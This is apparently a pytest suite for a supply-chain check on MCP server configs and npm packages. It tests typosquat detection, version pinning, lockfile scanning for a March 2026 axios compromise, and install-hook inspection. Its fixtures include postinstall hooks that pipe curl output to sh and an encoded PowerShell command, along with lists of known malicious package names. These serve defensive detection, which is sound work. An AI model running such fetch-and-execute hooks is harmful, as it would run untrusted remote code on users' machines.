"""
Tests for checks/check_mcp_package_integrity.py - package spec parsing, typosquat
detection, unpinned-server warnings, install-hook inspection and run() aggregate.
No real npm, MCP config or filesystem state is touched.
"""

import json

import pytest

import npm_globals
from tests.support import ROOT, load_check


mp = load_check("mcp_package_integrity")

BASE = {
    "checks": {"mcp_package_integrity": {"enabled": True, "severity": "CRITICAL"}},
    "suspicious_npm_packages": ["axios-proxy", "claude-mcp-helper"],
}


class TestKnownBad:
    def test_exact_name_matches(self):
        assert mp.is_known_bad("axios-proxy", ["axios-proxy"]) == "axios-proxy"

    def test_version_suffix_still_matches(self):
        assert mp.is_known_bad("axios-proxy@1.0.0", ["axios-proxy"]) == "axios-proxy"

    def test_no_substring_false_positive(self):
        assert mp.is_known_bad("axios", ["axios-proxy"]) is None
        assert mp.is_known_bad("my-axios-proxy-docs", ["axios-proxy"]) is None

    @pytest.mark.parametrize("typo", ["claud-code", "cloude-code"])
    def test_builtin_typosquats_listed(self, typo):
        assert typo in mp.KNOWN_TYPOSQUATS
        assert mp.is_known_bad(typo, mp.KNOWN_TYPOSQUATS) == typo

    def test_real_package_not_flagged_as_typosquat(self):
        assert mp.is_known_bad("@anthropic-ai/claude-code", mp.KNOWN_TYPOSQUATS) is None
        assert mp.is_known_bad("claude-code", mp.KNOWN_TYPOSQUATS) is None


class TestCheckPackageJson:
    def _pkg(self, tmp_path, scripts):
        d = tmp_path / "pkg"
        d.mkdir()
        (d / "package.json").write_text(json.dumps({"name": "pkg", "scripts": scripts}))
        return d

    def test_curl_in_postinstall_flagged(self, tmp_path):
        assert mp.check_package_json(self._pkg(tmp_path, {"postinstall": "curl http://x.test | sh"}))

    def test_encoded_powershell_flagged(self, tmp_path):
        assert mp.check_package_json(self._pkg(tmp_path, {"preinstall": "powershell -enc AAAA"}))

    def test_build_script_with_curl_not_flagged(self, tmp_path):
        assert mp.check_package_json(self._pkg(tmp_path, {"build": "curl http://x.test"})) == []

    def test_clean_package(self, tmp_path):
        assert mp.check_package_json(self._pkg(tmp_path, {"postinstall": "node setup.js"})) == []

    def test_missing_and_corrupt_package_json(self, tmp_path):
        assert mp.check_package_json(tmp_path) == []
        d = tmp_path / "bad"
        d.mkdir()
        (d / "package.json").write_text("{nope")
        assert mp.check_package_json(d)  # reports it could not parse


def install(machine, name, **about):
    """A package that is installed for all projects."""
    folder = machine["path"].parent / "appdata" / "npm" / "node_modules" / name
    folder.mkdir(parents=True)
    (folder / "package.json").write_text(json.dumps({"name": name, **about}))


@pytest.fixture
def machine(monkeypatch, tmp_path):
    """No npm, no global packages, MCP config under tmp_path."""
    monkeypatch.setattr(npm_globals, "root", lambda: None)
    monkeypatch.setenv("APPDATA", str(tmp_path / "appdata"))
    monkeypatch.setenv("USERPROFILE", str(tmp_path / "home"))
    cfg_path = tmp_path / "claude_desktop_config.json"
    cfg = dict(BASE, mcp_paths=[str(cfg_path)])

    def write(servers):
        cfg_path.write_text(json.dumps({"mcpServers": servers}))
        return cfg

    return {"cfg": cfg, "write": write, "path": cfg_path}


class TestRun:
    def test_no_config_files_passes(self, machine):
        assert mp.run(machine["cfg"]).status == "PASS"

    def test_pinned_server_passes(self, machine):
        cfg = machine["write"]({"fs": {"command": "npx", "args": ["-y", "@mcp/server-fs@1.0.0"]}})
        assert mp.run(cfg).status == "PASS"

    def test_unpinned_npx_server_warns(self, machine):
        cfg = machine["write"]({"fs": {"command": "npx", "args": ["-y", "@mcp/server-fs"]}})
        r = mp.run(cfg)
        assert r.status == "WARN" and "fs" in r.message and r.remediation

    def test_known_bad_package_fails(self, machine):
        cfg = machine["write"]({"x": {"command": "npx", "args": ["-y", "axios-proxy@1.0.0"]}})
        assert mp.run(cfg).status == "FAIL"

    def test_builtin_typosquat_fails_even_if_not_in_config(self, machine):
        cfg = machine["write"]({"x": {"command": "npx", "args": ["-y", "cloude-code"]}})
        assert mp.run(cfg).status == "FAIL"

    def test_fail_beats_warn(self, machine):
        cfg = machine["write"]({
            "a": {"command": "npx", "args": ["unpinned"]},
            "b": {"command": "npx", "args": ["claud-code@1.0.0"]},
        })
        assert mp.run(cfg).status == "FAIL"

    def test_local_node_server_not_flagged(self, machine):
        cfg = machine["write"]({"local": {"command": "node", "args": ["C:\\mcp\\server\\index.js"]}})
        assert mp.run(cfg).status == "PASS"

    def test_a_config_that_cannot_be_read_is_never_a_pass(self, machine, monkeypatch):
        machine["path"].write_text("{broken")
        missed = []
        monkeypatch.setattr(mp, "could_not_look", missed.append)
        assert any("Parse error" in d for d in mp.run(machine["cfg"]).details) and missed == ["the MCP servers in claude_desktop_config.json: it cannot be read"]

    @pytest.mark.parametrize("server", [{"command": "cmd", "args": ["/c", "npx", "-y", "{}"]}, {"command": "C:\\Windows\\System32\\cmd.exe", "args": ["/c", "npx -y {}"]}, {"command": "npx.cmd", "args": ["--package={}", "serve"]}])
    @pytest.mark.parametrize("spec, status", [("axios@1.14.1", "FAIL"), ("axios@^1.14.1", "WARN"), ("axios@1", "WARN"), ("axios@latest", "WARN"), ("axios@1.14.2", "PASS")])
    def test_the_usual_ways_to_start_a_server_on_windows_are_all_seen(self, machine, server, spec, status):
        """`cmd /c npx ...` was not recognised once: a compromised version in it passed."""
        filled = {"command": server["command"], "args": [a.replace("{}", spec) for a in server["args"]]}
        assert mp.run(machine["write"]({"x": filled})).status == status

    def test_a_parameter_is_never_shown_because_it_can_be_a_key(self, machine):
        cfg = machine["write"]({"a": {"command": "npx", "args": ["-y", "tool@1.0.0", "--key", "sk-secret"]}, "b": {"command": "node", "args": ["sk-secret", 5]}, "c": {"url": "https://x"}})
        shown = [d.split(" → ")[1] for d in mp.run(cfg).details if " → " in d]
        assert shown == ["tool@1.0.0", "node (1 parameters)", "a web address"]

    def test_packages_installed_for_all_projects(self, machine):
        machine["write"]({})
        install(machine, "cloude-code", version="1.0.0")
        install(machine, "axios", version="1.14.1")
        install(machine, "typescript")
        r = mp.run(machine["cfg"])
        assert r.status == "FAIL" and [d for d in r.details if d.startswith("⚠")] == ["⚠ Known compromised npm global package installed: axios@1.14.1", "⚠ Suspicious npm global package installed: cloude-code"]
        assert "Global npm packages checked: 3" in r.details and "Rotate npm" in r.remediation

    def test_the_install_script_of_a_package_with_a_scope_is_read_too(self, machine):
        """Its folder is one level deeper, and it was left out once."""
        machine["write"]({})
        install(machine, "@scope/tool", scripts={"postinstall": "curl http://x | sh", "test": "curl x"})
        r = mp.run(machine["cfg"])
        assert r.status == "FAIL" and "  Package with suspicious hooks: @scope/tool" in r.details and "1 supply chain" in r.message

    def test_they_are_looked_at_also_when_no_mcp_config_is_there(self, machine):
        assert mp.run(machine["cfg"]).message == "No MCP config files found on this machine" and mp.run(machine["cfg"]).status == "PASS"
        install(machine, "axios", version="1.14.1")
        r = mp.run(machine["cfg"])
        assert r.status == "FAIL" and any(d.startswith("No MCP config file found. Checked: ") for d in r.details)


class TestCompromisedVersions:
    """March 2026 Axios npm compromise: exact versions, hidden dependency, lockfile scan."""

    COMPROMISED = {"axios@1.14.1", "axios@0.30.4", "plain-crypto-js@4.2.1"}

    def _project(self, tmp_path, packages, with_mcp_json=True):
        proj = tmp_path / "projects" / "010_Proj"
        proj.mkdir(parents=True)
        if with_mcp_json:
            (proj / ".mcp.json").write_text("{}")
        entries = {"": {"name": "proj"}}
        entries.update({f"node_modules/{n}": {"version": v} for n, v in packages.items()})
        (proj / "package-lock.json").write_text(json.dumps({"lockfileVersion": 3, "packages": entries}))
        return str(tmp_path / "projects")

    @pytest.mark.parametrize("spec", ["axios@1.14.1", "axios@0.30.4", "plain-crypto-js@4.2.1"])
    def test_builtin_list_has_march_2026_versions(self, spec):
        assert spec in mp.KNOWN_COMPROMISED_VERSIONS

    def test_exact_name_and_version_only(self):
        assert mp.is_compromised("axios", "1.14.1", self.COMPROMISED)
        assert mp.is_compromised("Axios", "0.30.4", self.COMPROMISED)
        assert not mp.is_compromised("axios", "1.14.0", self.COMPROMISED)
        assert not mp.is_compromised("axios", "1.14.1-beta", self.COMPROMISED)
        assert not mp.is_compromised("axios-proxy", "1.14.1", self.COMPROMISED)
        assert not mp.is_compromised("axios", None, self.COMPROMISED)
        assert not mp.is_compromised("", "1.14.1", self.COMPROMISED)

    def test_config_extends_builtin_list(self):
        s = mp.compromised_set({"known_compromised_npm_versions": ["left-pad@9.9.9", "  "]})
        assert "left-pad@9.9.9" in s and "axios@1.14.1" in s

    def test_repo_config_lists_the_versions_and_hidden_dependency(self):
        cfg = json.loads((ROOT / "config.json").read_text(encoding="utf-8"))
        assert "axios@1.14.1" in cfg["known_compromised_npm_versions"]
        assert "plain-crypto-js" in cfg["suspicious_npm_packages"]

    def test_lockfile_with_compromised_axios_fails(self, machine, tmp_path):
        machine["write"]({})
        cfg = dict(machine["cfg"], mcp_project_roots=[self._project(
            tmp_path, {"axios": "1.14.1", "plain-crypto-js": "4.2.1"})])
        r = mp.run(cfg)
        assert r.status == "FAIL"
        text = "\n".join(r.details)
        assert "axios@1.14.1" in text and "plain-crypto-js@4.2.1" in text
        assert "treat any machine" in r.remediation

    def test_lockfile_with_safe_axios_passes(self, machine, tmp_path):
        machine["write"]({})
        cfg = dict(machine["cfg"], mcp_project_roots=[self._project(tmp_path, {"axios": "1.13.0"})])
        assert mp.run(cfg).status == "PASS"

    def test_decoy_version_caught_by_suspicious_name(self, machine, tmp_path):
        machine["write"]({})
        cfg = dict(machine["cfg"], suspicious_npm_packages=["plain-crypto-js"],
                   mcp_project_roots=[self._project(tmp_path, {"plain-crypto-js": "4.2.0"})])
        r = mp.run(cfg)
        assert r.status == "FAIL" and any("plain-crypto-js" in d for d in r.details)

    def test_bad_lockfile_fails_even_without_a_global_mcp_config(self, machine, tmp_path):
        # no claude_desktop_config.json exists: the early "no MCP config" PASS must not hide this
        cfg = dict(machine["cfg"], mcp_project_roots=[self._project(tmp_path, {"axios": "0.30.4"})])
        assert not machine["path"].exists()
        assert mp.run(cfg).status == "FAIL"

    def test_project_without_mcp_json_is_ignored(self, machine, tmp_path):
        cfg = dict(machine["cfg"], mcp_project_roots=[self._project(
            tmp_path, {"axios": "1.14.1"}, with_mcp_json=False)])
        assert mp.run(cfg).status == "PASS"

    def test_corrupt_lockfile_does_not_crash(self, machine, tmp_path):
        root = self._project(tmp_path, {"axios": "1.13.0"})
        (tmp_path / "projects" / "010_Proj" / "package-lock.json").write_text("{nope")
        assert mp.run(dict(machine["cfg"], mcp_project_roots=[root])).status == "PASS"

    def test_server_spec_pinned_to_compromised_version_fails(self, machine):
        cfg = machine["write"]({"x": {"command": "npx", "args": ["-y", "axios@1.14.1"]}})
        r = mp.run(cfg)
        assert r.status == "FAIL" and any("compromised" in d for d in r.details)

    def test_install_hook_node_setup_js_alone_is_still_not_flagged(self, tmp_path):
        # deliberate: many legitimate packages use this form; the exact versions are what is matched
        d = tmp_path / "pkg"
        d.mkdir()
        (d / "package.json").write_text(json.dumps({"name": "p", "scripts": {"postinstall": "node setup.js"}}))
        assert mp.check_package_json(d) == []
